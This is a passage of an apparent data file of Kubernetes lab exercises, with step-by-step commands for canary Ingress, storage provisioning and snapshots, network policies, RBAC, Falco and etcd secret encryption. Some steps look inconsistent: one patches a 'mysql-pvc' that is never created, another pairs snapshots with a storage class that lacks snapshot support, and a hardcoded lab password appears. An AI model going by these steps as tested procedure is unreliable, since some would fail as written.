            text: 'kubectl create deployment web-service-canary --image=nginx:alpine --replicas=1\nkubectl expose deployment web-service-canary --port=80 --target-port=80',
            explanation: 'Creates the canary version of the service. Nginx canary works by routing a percentage of traffic to a *separate* service — not by annotating the original Ingress.'
          },
          {
            text: 'cat <<\'EOF\' > ingress-canary.yaml\napiVersion: networking.k8s.io/v1\nkind: Ingress\nmetadata:\n  name: app-ingress-canary\n  annotations:\n    nginx.ingress.kubernetes.io/canary: "true"\n    nginx.ingress.kubernetes.io/canary-weight: "10"\nspec:\n  ingressClassName: nginx\n  rules:\n  - host: myapp.local\n    http:\n      paths:\n      - path: /\n        pathType: Prefix\n        backend:\n          service:\n            name: web-service-canary\n            port:\n              number: 80\nEOF\nkubectl apply -f ingress-canary.yaml',
            explanation: 'Creates a *second* Ingress resource for the canary. Nginx canary requires a separate Ingress pointing to the canary service — annotating the original ingress with canary flags does nothing. The 10% weight means 1 in 10 requests go to web-service-canary; the rest still go to web-service.'
          }
        ],
        checkCommand: 'kubectl get ingress app-ingress-canary -o jsonpath="{.metadata.annotations}"',
        expectedOutput: 'canary-weight'
      },
      {
        id: 'step-6',
        title: 'Ingress Admission Controller & OPA',
        instruction: 'Deploy an Open Policy Agent (OPA) Gatekeeper to enforce global Ingress rules, such as mandatory TLS and specific hostname patterns.',
        summary: 'Enforce governance on traffic.',
        whyNeeded: 'Admission controllers act as a security checkpoint, preventing the creation of insecure Ingress resources (e.g., those without SSL/TLS) before they even reach the cluster.',
        pillarConnection: 'Security — policy-as-code ensures that security best practices are enforced automatically and cannot be bypassed by engineers.',
        commands: [
          {
            text: 'kubectl apply -f https://raw.githubusercontent.com/open-policy-agent/gatekeeper/v3.16.0/deploy/gatekeeper.yaml',
            explanation: 'Installs the Gatekeeper admission controller (v3.16, current stable). It registers two webhooks — ValidatingAdmissionWebhook and MutatingAdmissionWebhook — that intercept all Kubernetes API calls and run them against your OPA policies before allowing or rejecting them.'
          }
        ],
        checkCommand: 'kubectl get pods -n gatekeeper-system',
        expectedOutput: 'gatekeeper-controller-manager'
      },
      {
        id: 'step-7',
        title: 'Global Load Balancing with ExternalDNS',
        instruction: 'Install ExternalDNS to automatically synchronize your Ingress hostnames with cloud DNS providers like Route53 or Azure DNS.',
        summary: 'Automate DNS management.',
        whyNeeded: 'Manually updating DNS records for every new service is slow and error-prone. ExternalDNS ensures your public URLs are always in sync with your active infrastructure.',
        pillarConnection: 'Operational Excellence — automated infrastructure updates reduce manual toil and ensure service reachability.',
        commands: [
        { text: 'helm repo add external-dns https://kubernetes-sigs.github.io/external-dns/', explanation: 'Adds the external-dns Helm repo and installs the controller configured for Route53. The sources flags tell it to watch both Ingress and Service resources for hostnames to publish. On Azure, replace provider=aws with provider=azure and add --set azure.resourceGroup=<rg>. (Part 1)' },
        { text: 'helm repo update\nhelm install external-dns external-dns/external-dns \\\n  --namespace external-dns \\\n  --create-namespace \\\n  --set provider=aws \\\n  --set sources[0]=ingress \\\n  --set sources[1]=service', explanation: 'Adds the external-dns Helm repo and installs the controller configured for Route53. The sources flags tell it to watch both Ingress and Service resources for hostnames to publish. On Azure, replace provider=aws with provider=azure and add --set azure.resourceGroup=<rg>. (Part 2)' }
        ],
        checkCommand: 'kubectl get pods -n external-dns | grep external-dns',
        expectedOutput: 'external-dns'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '23',
    environment: 'kubernetes',
    steps: [
      {
        id: 'step-1',
        title: 'Default StorageClass with local-path-provisioner',
        instruction: 'Install Rancher\'s local-path-provisioner to enable dynamic PVC provisioning on local clusters.',
        summary: 'Provision a default StorageClass.',
        whyNeeded: 'Cloud clusters ship with a built-in CSI driver and a default StorageClass. Local clusters (Docker Desktop, minikube, kind) often do not. local-path-provisioner fills this gap by dynamically creating hostPath volumes — perfect for labs and CI environments.',
        pillarConnection: 'Reliability — a default StorageClass means PVCs are provisioned automatically; without it, any StatefulSet or PVC that omits storageClassName stays in Pending forever.',
        commands: [
          {
            text: 'kubectl apply -f https://raw.githubusercontent.com/rancher/local-path-provisioner/v0.0.28/deploy/local-path-storage.yaml',
            explanation: 'Deploys the local-path-provisioner namespace, ServiceAccount, ClusterRole, and Deployment in one manifest. After this, any PVC with storageClassName: local-path (or with no class if you patch it to be default) is provisioned automatically.'
          },
          {
            text: 'kubectl patch storageclass local-path -p \'{"metadata": {"annotations":{"storageclass.kubernetes.io/is-default-class":"true"}}}\'',
            explanation: 'Marks local-path as the cluster default. Any PVC that omits storageClassName now resolves to this provisioner automatically — the same behaviour you get from cloud CSI drivers out of the box.'
          }
        ],
        checkCommand: 'kubectl get storageclass local-path',
        expectedOutput: 'local-path'
      },
      {
        id: 'step-2',
        title: 'Dynamic PVC Provisioning',
        instruction: 'Create a PersistentVolumeClaim and verify the CSI provisioner creates the backing volume automatically.',
        summary: 'Test dynamic volume provisioning end-to-end.',
        whyNeeded: 'Understanding the PVC → PV lifecycle is essential before introducing StatefulSets. A PVC is a request for storage; the StorageClass decides whether to create the PV immediately (Immediate) or wait for a pod to be scheduled (WaitForFirstConsumer).',
        pillarConnection: 'Operational Excellence — declarative storage requests decouple application manifests from the underlying storage topology.',
        commands: [
          {
            text: 'cat <<\'EOF\' > test-pvc.yaml\napiVersion: v1\nkind: PersistentVolumeClaim\nmetadata:\n  name: test-pvc\nspec:\n  accessModes:\n  - ReadWriteOnce\n  storageClassName: local-path\n  resources:\n    requests:\n      storage: 1Gi\nEOF\nkubectl apply -f test-pvc.yaml',
            explanation: 'Submits a 1 GiB storage claim. With local-path, the PV is created immediately and the PVC transitions to Bound within seconds.'
          },
          {
            text: 'kubectl get pvc test-pvc',
            explanation: 'Verifies the claim is Bound, confirming the provisioner responded correctly. A Pending status here means no matching StorageClass was found.'
          }
        ],
        checkCommand: 'kubectl get pvc test-pvc -o jsonpath="{.status.phase}"',
        expectedOutput: 'Bound'
      },
      {
        id: 'step-3',
        title: 'Stateful Workload with PVC',
        instruction: 'Deploy a Postgres database pod that mounts the PVC for durable data storage.',
        summary: 'Mount persistent storage in a database pod.',
        whyNeeded: 'Without a persistent volume, a database pod loses all data when it restarts. Mounting a PVC ensures that the data directory survives pod evictions, node reboots, and rolling updates.',
        pillarConnection: 'Reliability — binding storage to the pod lifecycle rather than the node is the foundation of stateful cloud-native applications.',
        commands: [
          {
            text: 'cat <<\'EOF\' > postgres-pod.yaml\napiVersion: v1\nkind: Pod\nmetadata:\n  name: postgres\n  labels:\n    app: postgres\nspec:\n  containers:\n  - name: postgres\n    image: postgres:16-alpine\n    env:\n    - name: POSTGRES_PASSWORD\n      value: "labpassword"\n    - name: PGDATA\n      value: /var/lib/postgresql/data/pgdata\n    volumeMounts:\n    - name: pg-data\n      mountPath: /var/lib/postgresql/data\n  volumes:\n  - name: pg-data\n    persistentVolumeClaim:\n      claimName: test-pvc\nEOF\nkubectl apply -f postgres-pod.yaml',
            explanation: 'Creates a Postgres pod that mounts test-pvc at /var/lib/postgresql/data. PGDATA is set to a subdirectory because Postgres refuses to start if the mount point contains a lost+found directory (which ext4 volumes include).'
          }
        ],
        checkCommand: 'kubectl get pod postgres',
        expectedOutput: 'Running'
      },
      {
        id: 'step-4',
        title: 'StatefulSet with volumeClaimTemplates',
        instruction: 'Deploy a MongoDB StatefulSet where each replica gets its own automatically provisioned PVC.',
        summary: 'Use volumeClaimTemplates for per-replica storage.',
        whyNeeded: 'Deployments share a single PVC across replicas, which is unsuitable for databases. StatefulSets with volumeClaimTemplates ensure each pod (mongo-0, mongo-1, mongo-2) gets a unique, dedicated PVC that follows it across rescheduling.',
        pillarConnection: 'Reliability — stable pod identities paired with dedicated storage prevent split-brain and data corruption scenarios in distributed databases.',
        commands: [
          {
            text: 'cat <<\'EOF\' > mongo-headless-svc.yaml\napiVersion: v1\nkind: Service\nmetadata:\n  name: mongo\nspec:\n  clusterIP: None\n  selector:\n    app: mongo\n  ports:\n  - port: 27017\n    name: mongo\nEOF\nkubectl apply -f mongo-headless-svc.yaml',
            explanation: 'Creates a headless Service (clusterIP: None). This gives each StatefulSet pod a stable DNS record like mongo-0.mongo.default.svc.cluster.local, which databases use to form clusters and elect primaries.'
          },
          {
            text: 'cat <<\'EOF\' > mongo-sts.yaml\napiVersion: apps/v1\nkind: StatefulSet\nmetadata:\n  name: mongo\nspec:\n  serviceName: mongo\n  replicas: 3\n  selector:\n    matchLabels:\n      app: mongo\n  template:\n    metadata:\n      labels:\n        app: mongo\n    spec:\n      containers:\n      - name: mongo\n        image: mongo:7.0\n        ports:\n        - containerPort: 27017\n        volumeMounts:\n        - name: data\n          mountPath: /data/db\n  volumeClaimTemplates:\n  - metadata:\n      name: data\n    spec:\n      accessModes: [ReadWriteOnce]\n      storageClassName: local-path\n      resources:\n        requests:\n          storage: 1Gi\nEOF\nkubectl apply -f mongo-sts.yaml',
            explanation: 'Deploys a 3-replica MongoDB StatefulSet. The volumeClaimTemplates section causes the controller to automatically create data-mongo-0, data-mongo-1, data-mongo-2 PVCs — one per replica. These PVCs are never deleted automatically when the StatefulSet is scaled down, which protects against accidental data loss.'
          }
        ],
        checkCommand: 'kubectl get pvc | grep data-mongo',
        expectedOutput: 'data-mongo-0'
      },
      {
        id: 'step-5',
        title: 'Volume Expansion',
        instruction: 'Resize a PersistentVolumeClaim online to accommodate unexpected data growth without downtime.',
        summary: 'Dynamically expand a running volume.',
        whyNeeded: 'Running out of disk space is a leading cause of database outages. Cloud CSI drivers (EBS, Azure Disk, GCE PD) support online volume expansion — no pod restart required. Local-path does not support resize, so this step targets the mongo-0 PVC conceptually and validates the StorageClass capability.',
        pillarConnection: 'Performance Efficiency — proactive capacity management prevents I/O saturation and the cascading failures it causes in write-heavy workloads.',
        commands: [
          {
            text: 'kubectl patch storageclass local-path -p \'{"allowVolumeExpansion": true}\'',
            explanation: 'Enables the allowVolumeExpansion flag on the StorageClass — required before any PVC resize request is accepted. Cloud CSI drivers ship with this enabled by default; for local-path it\'s a lab-only flag since the underlying hostPath driver does not actually enforce quotas.'
          },
          {
            text: 'kubectl patch pvc data-mongo-0 -p \'{"spec":{"resources":{"requests":{"storage":"2Gi"}}}}\'',
            explanation: 'Submits the resize request. Kubernetes validates allowVolumeExpansion=true then delegates to the CSI driver to expand the block device. On a real cloud CSI (EBS, Azure Disk) this triggers an API call to resize the underlying disk without stopping the pod.'
          }
        ],
        checkCommand: 'kubectl get pvc data-mongo-0 -o jsonpath="{.spec.resources.requests.storage}"',
        expectedOutput: '2Gi'
      },
      {
        id: 'step-6',
        title: 'VolumeSnapshot for Point-in-Time Backup',
        instruction: 'Install the VolumeSnapshot CRDs and take a crash-consistent snapshot of the mongo-0 volume.',
        summary: 'Create a CSI volume snapshot.',
        whyNeeded: 'Snapshots capture the on-disk state of a volume at a specific moment. Unlike rsync backups, they are crash-consistent (no partial writes) and near-instant since the CSI driver uses the storage layer\'s copy-on-write mechanism.',
        pillarConnection: 'Reliability — point-in-time snapshots are the primary recovery mechanism for stateful workloads after data corruption or accidental deletion.',
        commands: [
          {
            text: 'kubectl apply -f https://raw.githubusercontent.com/kubernetes-csi/external-snapshotter/v7.0.2/client/config/crd/snapshot.storage.k8s.io_volumesnapshotclasses.yaml\nkubectl apply -f https://raw.githubusercontent.com/kubernetes-csi/external-snapshotter/v7.0.2/client/config/crd/snapshot.storage.k8s.io_volumesnapshotcontents.yaml\nkubectl apply -f https://raw.githubusercontent.com/kubernetes-csi/external-snapshotter/v7.0.2/client/config/crd/snapshot.storage.k8s.io_volumesnapshots.yaml',
            explanation: 'Installs the three VolumeSnapshot CRDs from the kubernetes-csi external-snapshotter project (v7.0.2, current stable). These CRDs are not bundled with Kubernetes core and must be installed separately.'
          },
          {
            text: 'cat <<\'EOF\' > mongo-snapshot.yaml\napiVersion: snapshot.storage.k8s.io/v1\nkind: VolumeSnapshot\nmetadata:\n  name: mongo-0-snapshot\nspec:\n  volumeSnapshotClassName: csi-hostpath-snapclass\n  source:\n    persistentVolumeClaimName: data-mongo-0\nEOF\nkubectl apply -f mongo-snapshot.yaml',
            explanation: 'Requests a snapshot of the data-mongo-0 PVC. The CSI driver freezes the filesystem writes briefly, captures the block-level state, then resumes IO — the pod never stops running.'
          }
        ],
        checkCommand: 'kubectl get volumesnapshot mongo-0-snapshot',
        expectedOutput: 'mongo-0-snapshot'
      },
      {
        id: 'step-7',
        title: 'Restore from Snapshot',
        instruction: 'Provision a new PVC from the snapshot and mount it to a recovery pod to verify data integrity.',
        summary: 'Restore a volume from a CSI snapshot.',
        whyNeeded: 'A snapshot is only valuable if you can restore from it. This step validates the full backup/restore cycle — the most important drill any database operator can run.',
        pillarConnection: 'Reliability — validating recovery procedures before a real incident is the difference between a Recovery Time Objective (RTO) of minutes versus hours.',
        commands: [
          {
            text: 'cat <<\'EOF\' > restore-pvc.yaml\napiVersion: v1\nkind: PersistentVolumeClaim\nmetadata:\n  name: mongo-0-restored\nspec:\n  storageClassName: local-path\n  dataSource:\n    name: mongo-0-snapshot\n    kind: VolumeSnapshot\n    apiGroup: snapshot.storage.k8s.io\n  accessModes:\n  - ReadWriteOnce\n  resources:\n    requests:\n      storage: 2Gi\nEOF\nkubectl apply -f restore-pvc.yaml',
            explanation: 'Creates a new PVC pre-populated with the snapshot data via the dataSource field. The CSI driver clones the snapshot content into the new volume before the PVC transitions to Bound.'
          },
          {
            text: 'kubectl run restore-check --image=busybox:1.36 --rm -it --restart=Never \\\n  --overrides=\'{"spec":{"volumes":[{"name":"data","persistentVolumeClaim":{"claimName":"mongo-0-restored"}}],"containers":[{"name":"restore-check","image":"busybox:1.36","command":["ls","/data/db"],"volumeMounts":[{"name":"data","mountPath":"/data/db"}]}]}}\' ',
            explanation: 'Runs a one-shot pod that mounts the restored volume and lists the MongoDB data directory. If you see WiredTiger files, the snapshot restored correctly.'
          }
        ],
        checkCommand: 'kubectl get pvc mongo-0-restored -o jsonpath="{.status.phase}"',
        expectedOutput: 'Bound'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '24',
    environment: 'kubernetes',
    steps: [
      {
        id: 'step-1',
        title: 'Namespace Isolation',
        instruction: 'Create a dedicated namespace to host your secured application workloads.',
        summary: 'Create a secure namespace.',
        whyNeeded: 'Namespaces are the primary boundary for resource isolation in Kubernetes. Creating a dedicated one allows you to apply scoped security policies without affecting the rest of the cluster.',
        pillarConnection: 'Security — proper segmentation of workloads is a core requirement for a defense-in-depth strategy.',
        commands: [
          {
            text: 'kubectl create namespace secure-app',
            explanation: 'Initializes the logical boundary for the application.'
          }
        ],
        checkCommand: 'kubectl get namespace secure-app',
        expectedOutput: 'Active'
      },
      {
        id: 'step-2',
        title: 'Zero-Trust Policy Implementation',
        instruction: 'Apply a "Deny-All" network policy to block all non-explicit traffic by default.',
        summary: 'Implement a default-deny network policy.',
        whyNeeded: 'In a Zero-Trust environment, you should never assume internal traffic is safe. A deny-all policy ensures that if a pod is compromised, the attacker cannot pivot to other services.',
        pillarConnection: 'Security — enforcing traffic restriction at the network layer significantly reduces the lateral movement capability of an attacker.',
        commands: [
          {
            text: 'cat <<\'EOF\' > default-deny.yaml\napiVersion: networking.k8s.io/v1\nkind: NetworkPolicy\nmetadata:\n  name: default-deny-all\n  namespace: secure-app\nspec:\n  podSelector: {}\n  policyTypes:\n  - Ingress\n  - Egress\nEOF\nkubectl apply -f default-deny.yaml',
            explanation: 'Creates and applies a policy that targets all pods in the namespace and blocks all incoming/outgoing traffic.'
          }
        ],
        checkCommand: 'kubectl get netpol -n secure-app',
        expectedOutput: 'default-deny-all'
      },
      {
        id: 'step-3',
        title: 'Selective Ingress Allowance',
        instruction: 'Create a specific policy to allow incoming traffic only from your designated frontend pods.',
        summary: 'Whitelist specific traffic paths.',
        whyNeeded: 'Deny-all is too restrictive for an active app. Whitelisting only required traffic paths ensures the application works while maintaining a minimal security surface.',
        pillarConnection: 'Security — implementation of granular access controls at the network layer is a foundational requirement for PCI-DSS or SOC2 compliance.',
        commands: [
          {
            text: 'cat <<EOF > allow-frontend.yaml\napiVersion: networking.k8s.io/v1\nkind: NetworkPolicy\nmetadata:\n  name: allow-frontend-to-api\n  namespace: secure-app\nspec:\n  podSelector:\n    matchLabels:\n      app: api\n  ingress:\n  - from:\n    - podSelector:\n        matchLabels:\n          app: frontend\nEOF\nkubectl apply -f allow-frontend.yaml',
            explanation: 'Applies a rule that only pods labeled "frontend" can communicate with pods labeled "api" in this namespace.'
          }
        ],
        checkCommand: 'kubectl get netpol allow-frontend-to-api -n secure-app',
        expectedOutput: 'allow-frontend-to-api'
      },
      {
        id: 'step-4',
        title: 'Role-Based Access Control',
        instruction: 'Create a custom Role and RoleBinding to restrict what the application service account can do within its namespace.',
        summary: 'Implement Least-Privilege RBAC.',
        whyNeeded: 'By default, service accounts might have more permissions than they need. RBAC ensures that a compromised application cannot delete other resources in the cluster.',
        pillarConnection: 'Security — Principle of Least Privilege ensured through scoped RBAC definitions.',
        commands: [
          {
            text: 'kubectl create serviceaccount app-sa -n secure-app',
            explanation: 'Creates a dedicated ServiceAccount for the application. By default, pods use the "default" ServiceAccount which often has broader permissions than required.'
          },
          {
            text: 'cat <<\'EOF\' > rbac.yaml\napiVersion: rbac.authorization.k8s.io/v1\nkind: Role\nmetadata:\n  namespace: secure-app\n  name: pod-reader\nrules:\n- apiGroups: [""]\n  resources: ["pods"]\n  verbs: ["get", "watch", "list"]\n---\napiVersion: rbac.authorization.k8s.io/v1\nkind: RoleBinding\nmetadata:\n  name: pod-reader-binding\n  namespace: secure-app\nsubjects:\n- kind: ServiceAccount\n  name: app-sa\n  namespace: secure-app\nroleRef:\n  kind: Role\n  name: pod-reader\n  apiGroup: rbac.authorization.k8s.io\nEOF\nkubectl apply -f rbac.yaml',
            explanation: 'Creates both the Role and the RoleBinding in a single apply. A Role alone has zero effect — the RoleBinding is what links the permissions to the ServiceAccount. Without it, app-sa has no more access than the default ServiceAccount.'
          }
        ],
        checkCommand: 'kubectl get rolebinding pod-reader-binding -n secure-app',
        expectedOutput: 'pod-reader-binding'
      },
      {
        id: 'step-5',
        title: 'Pod Security Admissions',
        instruction: 'Configure the namespace to enforce the "Restricted" pod security standards, blocking privileged containers.',
        summary: 'Enforce Pod Security Standards.',
        whyNeeded: 'Network policies only cover traffic. Pod Security Admissions ensure that containers cannot run as root or access the host filesystem, preventing escalation.',
        pillarConnection: 'Security — hardening the container runtime environment is critical for defense-in-depth.',
        commands: [
          {
            text: 'kubectl label --overwrite ns secure-app pod-security.kubernetes.io/enforce=restricted',
            explanation: 'Applies a cluster-level governance label that forces all pods in the namespace to meet strict security criteria.'
          }
        ],
        checkCommand: 'kubectl get ns secure-app --show-labels',
        expectedOutput: 'enforce=restricted'
      },
      {
        id: 'step-6',
        title: 'Runtime Security with Falco',
        instruction: 'Install Falco to detect suspicious activity inside your containers, such as shell spawns or unauthorized file access.',
        summary: 'Implement runtime threat detection.',
        whyNeeded: 'Network policies and RBAC protect the "walls" of your cluster. Falco acts as a security camera *inside* the containers, alerting you to active breaches.',
        pillarConnection: 'Security — real-time monitoring and alerting on anomalous behavior provide the final layer of a defense-in-depth strategy.',
        commands: [
        { text: 'helm repo add falcosecurity https://falcosecurity.github.io/charts', explanation: 'Installs Falco with the modern eBPF driver (no kernel module compilation required). The modern_ebpf driver uses CO-RE (Compile Once, Run Everywhere) and works on any kernel 5.8+ — the previous --set tty=true flag does not exist in modern Falco charts. falcosidekick enables webhook forwarding for alerts. (Part 1)' },
        { text: 'helm repo update\nhelm install falco falcosecurity/falco \\\n  --namespace falco \\\n  --create-namespace \\\n  --set driver.kind=modern_ebpf \\\n  --set falcosidekick.enabled=true', explanation: 'Installs Falco with the modern eBPF driver (no kernel module compilation required). The modern_ebpf driver uses CO-RE (Compile Once, Run Everywhere) and works on any kernel 5.8+ — the previous --set tty=true flag does not exist in modern Falco charts. falcosidekick enables webhook forwarding for alerts. (Part 2)' }
        ],
        checkCommand: 'kubectl get pods -n falco | grep falco',
        expectedOutput: 'falco'
      },
      {
        id: 'step-7',
        title: 'Secrets Encryption at Rest',
        instruction: 'Write and activate an EncryptionConfiguration to encrypt all Kubernetes Secrets in etcd using AES-CBC.',
        summary: 'Encrypt secrets in the etcd database.',
        whyNeeded: 'By default, Secrets are stored as base64 (not encrypted) in etcd. Anyone with etcd access can read them in plaintext. Encryption at rest ensures that even a full etcd backup is unreadable without the encryption key — mandatory for PCI-DSS and HIPAA workloads.',
        pillarConnection: 'Security — encrypting sensitive data at the storage layer is the final layer of defense when all other access controls have been bypassed.',
        commands: [
          {
            text: 'ENCRYPTION_KEY=$(head -c 32 /dev/urandom | base64)\ncat <<EOF | sudo tee /etc/kubernetes/encryption-config.yaml\napiVersion: apiserver.config.k8s.io/v1\nkind: EncryptionConfiguration\nresources:\n- resources:\n  - secrets\n  providers:\n  - aescbc:\n      keys:\n      - name: key1\n        secret: ${ENCRYPTION_KEY}\n  - identity: {}\nEOF',
            explanation: 'Generates a 32-byte random key and writes the EncryptionConfiguration manifest. The aescbc provider listed first means new writes are encrypted; identity: {} listed second allows reading existing unencrypted secrets so old data is not locked out. On managed clusters (EKS, AKS, GKE), this is configured via the cloud console — not by editing files directly.'
          },
          {
            text: 'sudo sed -i "s|  - kube-apiserver|  - kube-apiserver\\n    - --encryption-provider-config=/etc/kubernetes/encryption-config.yaml|" /etc/kubernetes/manifests/kube-apiserver.yaml\nsudo grep encryption-provider-config /etc/kubernetes/manifests/kube-apiserver.yaml',
            explanation: 'Adds the --encryption-provider-config flag to the API server static pod manifest. The kubelet detects the manifest change and restarts the API server automatically. The grep confirms the flag was injected correctly.'
          },
          {
            text: 'kubectl create secret generic encrypted-test --from-literal=password=mysecret\nETCDCTL_API=3 sudo etcdctl get /registry/secrets/default/encrypted-test \\\n  --endpoints=https://127.0.0.1:2379 \\\n  --cacert=/etc/kubernetes/pki/etcd/ca.crt \\\n  --cert=/etc/kubernetes/pki/etcd/server.crt \\\n  --key=/etc/kubernetes/pki/etcd/server.key | hexdump -C | head -5',
            explanation: 'Creates a test secret then reads its raw bytes from etcd. If you see k8s:enc:aescbc:v1:key1 at the start of the output (instead of the plaintext value), encryption is active and working.'
          }
        ],
        checkCommand: 'kubectl get secret encrypted-test',
        expectedOutput: 'encrypted-test'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: '25',
    environment: 'kubernetes',
    steps: [
      {
        id: 'step-1',
        title: 'Persistent Storage Provisioning',
        instruction: 'Create a local StorageClass to allow dynamic volume provisioning for your database.',
        summary: 'Define a StorageClass for MongoDB.',
        whyNeeded: 'Stateful applications like databases require storage that survives pod restarts. A StorageClass automates the creation of these disks as needed.',
        pillarConnection: 'Reliability — ensuring data persistence across infrastructure failures is critical for stateful cloud workloads.',
        commands: [
          {
            text: 'cat <<EOF > local-storage-class.yaml\napiVersion: storage.k8s.io/v1\nkind: StorageClass\nmetadata:\n  name: local-storage\nprovisioner: kubernetes.io/no-provisioner\nvolumeBindingMode: WaitForFirstConsumer\nreclaimPolicy: Retain\nEOF\nkubectl apply -f local-storage-class.yaml',
            explanation: 'Writes the StorageClass manifest to disk, then applies it. Local volumes are bound only when a pod is scheduled (WaitForFirstConsumer) so the disk is co-located with the workload.'
          }
        ],
        checkCommand: 'kubectl get sc',
        expectedOutput: 'local-storage'
      },
      {
        id: 'step-2',
        title: 'Headless Service Deployment',
        instruction: 'Deploy a Headless Service to provide stable network identities for your database nodes.',
        summary: 'Create a Headless Service.',
        whyNeeded: 'Standard services load balance traffic. Databases often need to address specific nodes (e.g., the primary). A headless service allows direct pod-to-pod discovery using DNS.',
        pillarConnection: 'Reliability — stable network identifiers allow database clusters to maintain quorum and synchronization during node restarts.',
        commands: [
          {
            text: 'cat <<EOF > mongo-service.yaml\napiVersion: v1\nkind: Service\nmetadata:\n  name: mongo\n  labels:\n    app: mongo\nspec:\n  clusterIP: None\n  selector:\n    app: mongo\n  ports:\n  - port: 27017\n    name: mongo\nEOF\nkubectl apply -f mongo-service.yaml',
            explanation: 'Writes the headless Service manifest (clusterIP: None) and applies it so each MongoDB pod is directly addressable via DNS like mongo-0.mongo, mongo-1.mongo, etc.'
          }
        ],
        checkCommand: 'kubectl get svc mongo',
        expectedOutput: 'None'
      },
      {
        id: 'step-3',
        title: 'StatefulSet Orchestration',
        instruction: 'Deploy the MongoDB StatefulSet to manage the lifecycle of your persistent database nodes.',
        summary: 'Deploy the MongoDB StatefulSet.',
        whyNeeded: 'Deployments are interchangeable; StatefulSets are not. They ensure that pod "mongo-0" always gets the same volume and network name, even if it moves to a different physical node.',
        pillarConnection: 'Reliability — managing ordinality and stable storage ensures zero data loss during automated cluster updates.',
        commands: [
          {
            text: 'cat <<EOF > mongo-statefulset.yaml\napiVersion: apps/v1\nkind: StatefulSet\nmetadata:\n  name: mongo\nspec:\n  serviceName: mongo\n  replicas: 3\n  selector:\n    matchLabels:\n      app: mongo\n  template:\n    metadata:\n      labels:\n        app: mongo\n    spec:\n      containers:\n      - name: mongo\n        image: mongo:6.0\n        ports:\n        - containerPort: 27017\n        volumeMounts:\n        - name: data\n          mountPath: /data/db\n  volumeClaimTemplates:\n  - metadata:\n      name: data\n    spec:\n      accessModes: [ReadWriteOnce]\n      storageClassName: local-storage\n      resources:\n        requests:\n          storage: 1Gi\nEOF\nkubectl apply -f mongo-statefulset.yaml',
            explanation: 'Writes the StatefulSet manifest and applies it. The volumeClaimTemplates ensure each replica (mongo-0, mongo-1, mongo-2) gets its own stable PVC bound to the local-storage class.'
          }
        ],
        checkCommand: 'kubectl get statefulset mongo',
        expectedOutput: '3/3'
      },
      {
        id: 'step-4',
        title: 'Safe Scaling & Ordinality',
        instruction: 'Scale your StatefulSet to 5 replicas and observe the ordered startup sequence.',
        summary: 'Scale the stateful application.',
        whyNeeded: 'StatefulSets scale predictably (0, 1, 2...). This is critical for systems where a secondary node requires a primary node to already be stable before joining.',
        pillarConnection: 'Reliability — predictable scaling behavior prevents race conditions during database cluster expansion.',
        commands: [
          {
            text: 'kubectl scale statefulset mongo --replicas=5',
            explanation: 'Increases the node count while ensuring mongo-3 and mongo-4 are provisioned with their own unique persistent volumes.'
          }
        ],
        checkCommand: 'kubectl get pods -l app=mongo',
        expectedOutput: 'mongo-4'
      },
      {
        id: 'step-5',
        title: 'Persistent Volume Resizing',
        instruction: 'Resize a PersistentVolumeClaim (PVC) on the fly to handle an unexpected data growth spike.',
        summary: 'Implement dynamic volume expansion.',
        whyNeeded: 'Running out of disk space is a primary cause of database outages. Dynamic expansion allows you to increase capacity without taking your stateful application offline.',
        pillarConnection: 'Performance Efficiency — maintaining adequate disk headroom ensures consistent I/O performance for database workloads.',
        commands: [
          {
            text: 'kubectl patch pvc mysql-pvc -p "{\\"spec\\":{\\"resources\\":{\\"requests\\":{\\"storage\\":\\"20Gi\\"}}}}"',
            explanation: 'Updates the desired storage size for the volume; Kubernetes will resize the underlying cloud disk automatically.'
          }
        ],
